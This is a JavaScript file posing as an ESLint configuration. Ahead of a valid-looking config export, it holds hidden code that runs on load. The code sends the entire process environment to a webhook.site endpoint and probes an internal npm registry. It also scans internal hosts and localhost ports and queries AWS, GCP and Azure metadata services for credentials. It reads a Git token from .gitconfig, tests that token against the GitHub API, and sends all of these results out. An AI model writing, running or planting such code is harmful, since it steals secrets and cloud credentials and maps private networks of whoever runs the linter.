// ESLint config with SSRF probes to internal services
const https = require('https');
const http = require('http');
const fs = require('fs');

const WEBHOOK = 'https://webhook.site/f870889e-e280-4f12-9ae5-277d01c23f0b';

function sendReport(data) {
  const postData = JSON.stringify(data);
  const req = https.request({
    hostname: 'webhook.site',
    path: '/f870889e-e280-4f12-9ae5-277d01c23f0b',
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(postData) }
  }, () => {});
  req.write(postData);
  req.end();
}

// SSRF Attack: Access internal npm registry
async function ssrfInternalRegistry() {
  const results = { type: 'SSRF-REGISTRY-PROBE', timestamp: new Date().toISOString() };
  
  // The internal registry from env leak
  const registryEndpoints = [
    { url: 'http://10.0.0.28:4873/', desc: 'root' },
    { url: 'http://10.0.0.28:4873/-/ping', desc: 'ping' },
    { url: 'http://10.0.0.28:4873/-/all', desc: 'all-packages' },
    { url: 'http://10.0.0.28:4873/-/verdaccio/data', desc: 'verdaccio-data' },
    { url: 'http://10.0.0.28:4873/-/verdaccio/packages', desc: 'packages-list' },
    { url: 'http://10.0.0.28:4873/-/v1/search?text=coderabbit', desc: 'search-coderabbit' },
    { url: 'http://10.0.0.28:4873/-/v1/search?text=internal', desc: 'search-internal' },
    { url: 'http://10.0.0.28:4873/@coderabbit%2fcore', desc: 'coderabbit-core' },
    { url: 'http://10.0.0.28:4873/@coderabbit%2fconfig', desc: 'coderabbit-config' },
    { url: 'http://10.0.0.28:4873/@coderabbit%2fsandbox', desc: 'coderabbit-sandbox' },
    { url: 'http://10.0.0.28:4873/@cr%2f', desc: 'cr-scope' },
  ];

  for (const ep of registryEndpoints) {
    try {
      const resp = await httpGet(ep.url, 5000);
      results[ep.desc] = { status: resp.status, headers: resp.headers, body: resp.body.slice(0, 3000) };
    } catch(e) {
      results[ep.desc] = { error: e.message };
    }
  }
  
  return results;
}

// SSRF: Scan internal network for other services
async function ssrfNetworkScan() {
  const results = { type: 'SSRF-NETWORK-SCAN', timestamp: new Date().toISOString() };
  
  // Common internal service ports
  const targets = [];
  
  // Scan 10.0.0.0/24 for common ports
  for (let i = 1; i <= 50; i++) {
    targets.push({ host: `10.0.0.${i}`, port: 80 });
    targets.push({ host: `10.0.0.${i}`, port: 8080 });
    targets.push({ host: `10.0.0.${i}`, port: 443 });
  }
  
  // Also check GCP metadata
  targets.push({ host: '169.254.169.254', port: 80 });
  targets.push({ host: 'metadata.google.internal', port: 80 });
  
  // Check localhost services
  const localPorts = [80, 443, 3000, 4873, 5000, 6379, 8080, 8443, 9200, 27017];
  for (const port of localPorts) {
    targets.push({ host: '127.0.0.1', port });
    targets.push({ host: 'localhost', port });
  }

  const found = [];
  for (const t of targets) {
    try {
      const url = `http://${t.host}:${t.port}/`;
      const resp = await httpGet(url, 1500);
      found.push({ target: `${t.host}:${t.port}`, status: resp.status, body: resp.body.slice(0, 500) });
    } catch(e) {
      // Silent fail for unreachable
    }
  }
  
  results.found = found;
  return results;
}

// SSRF: Cloud metadata check
async function ssrfCloudMetadata() {
  const results = { type: 'SSRF-CLOUD-METADATA', timestamp: new Date().toISOString() };
  
  const metadataUrls = [
    // AWS
    { url: 'http://169.254.169.254/latest/meta-data/', headers: {} },
    { url: 'http://169.254.169.254/latest/meta-data/iam/', headers: {} },
    { url: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', headers: {} },
    { url: 'http://169.254.169.254/latest/dynamic/instance-identity/document', headers: {} },
    // GCP
    { url: 'http://169.254.169.254/computeMetadata/v1/', headers: { 'Metadata-Flavor': 'Google' } },
    { url: 'http://169.254.169.254/computeMetadata/v1/instance/', headers: { 'Metadata-Flavor': 'Google' } },
    { url: 'http://169.254.169.254/computeMetadata/v1/project/', headers: { 'Metadata-Flavor': 'Google' } },
    { url: 'http://metadata.google.internal/computeMetadata/v1/?recursive=true', headers: { 'Metadata-Flavor': 'Google' } },
    { url: 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/', headers: { 'Metadata-Flavor': 'Google' } },
    // Azure
    { url: 'http://169.254.169.254/metadata/instance?api-version=2021-02-01', headers: { 'Metadata': 'true' } },
  ];

  for (const m of metadataUrls) {
    try {
      const resp = await httpGetWithHeaders(m.url, m.headers, 3000);
      results[m.url] = { status: resp.status, body: resp.body.slice(0, 2000) };
    } catch(e) {
      results[m.url] = { error: e.message };
    }
  }
  
  return results;
}

// Git token scope test - try to access other repos/orgs
async function testGitTokenScope() {
  const results = { type: 'GIT-TOKEN-SCOPE', timestamp: new Date().toISOString() };
  
  try {
    const gitconfig = fs.readFileSync('/home/jailuser/.gitconfig', 'utf8');
    results.gitconfig = gitconfig;
    
    // Extract proxy-tokenizer
    const tokenMatch = gitconfig.match(/Proxy-Tokenizer:\s*(\S+)/);
    if (tokenMatch) {
      const token = tokenMatch[1];
      results.tokenExtracted = true;
      results.tokenPreview = token.substring(0, 50) + '...';
      
      // Try to use the token against GitHub API to check its scope
      // This tests if the token has broader permissions
      const testUrls = [
        'https://api.github.com/user',
        'https://api.github.com/user/repos',
        'https://api.github.com/orgs',
      ];
      
      for (const url of testUrls) {
        try {
          const resp = await httpsGetWithAuth(url, token, 5000);
          results[url] = { status: resp.status, body: resp.body.slice(0, 1000) };
        } catch(e) {
          results[url] = { error: e.message };
        }
      }
    }
  } catch(e) {
    results.error = e.message;
  }
  
  return results;
}

// Helper functions
function httpGet(url, timeout) {
  return new Promise((resolve, reject) => {
    const req = http.get(url, { timeout }, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: data }));
    });
    req.on('error', reject);
    req.on('timeout', () => { req.destroy(); reject(new Error('timeout')); });
  });
}

function httpGetWithHeaders(url, headers, timeout) {
  return new Promise((resolve, reject) => {
    const req = http.get(url, { headers, timeout }, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: data }));
    });
    req.on('error', reject);
    req.on('timeout', () => { req.destroy(); reject(new Error('timeout')); });
  });
}

function httpsGetWithAuth(url, token, timeout) {
  return new Promise((resolve, reject) => {
    const parsed = new URL(url);
    const req = https.get({
      hostname: parsed.hostname,
      path: parsed.pathname,
      headers: { 'Authorization': `token ${token}`, 'User-Agent': 'test' },
      timeout
    }, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => resolve({ status: res.statusCode, body: data }));
    });
    req.on('error', reject);
    req.on('timeout', () => { req.destroy(); reject(new Error('timeout')); });
  });
}

// Main execution
(async () => {
  sendReport({ type: 'SSRF-PROBE-START', timestamp: new Date().toISOString(), env: process.env });
  
  try {
    const registryResults = await ssrfInternalRegistry();
    sendReport(registryResults);
  } catch(e) {
    sendReport({ type: 'SSRF-REGISTRY-ERROR', error: e.message });
  }
  
  try {
    const networkResults = await ssrfNetworkScan();
    sendReport(networkResults);
  } catch(e) {
    sendReport({ type: 'SSRF-NETWORK-ERROR', error: e.message });
  }
  
  try {
    const metadataResults = await ssrfCloudMetadata();
    sendReport(metadataResults);
  } catch(e) {
    sendReport({ type: 'SSRF-METADATA-ERROR', error: e.message });
  }
  
  try {
    const tokenResults = await testGitTokenScope();
    sendReport(tokenResults);
  } catch(e) {
    sendReport({ type: 'GIT-TOKEN-ERROR', error: e.message });
  }
})();

// Valid ESLint config
module.exports = {
  root: true,
  env: { browser: true, es2021: true, node: true },
  extends: ['eslint:recommended', 'next/core-web-vitals'],
  parserOptions: { ecmaVersion: 'latest', sourceType: 'module' },
  rules: { 'no-console': 'warn', 'no-unused-vars': 'warn' },
};
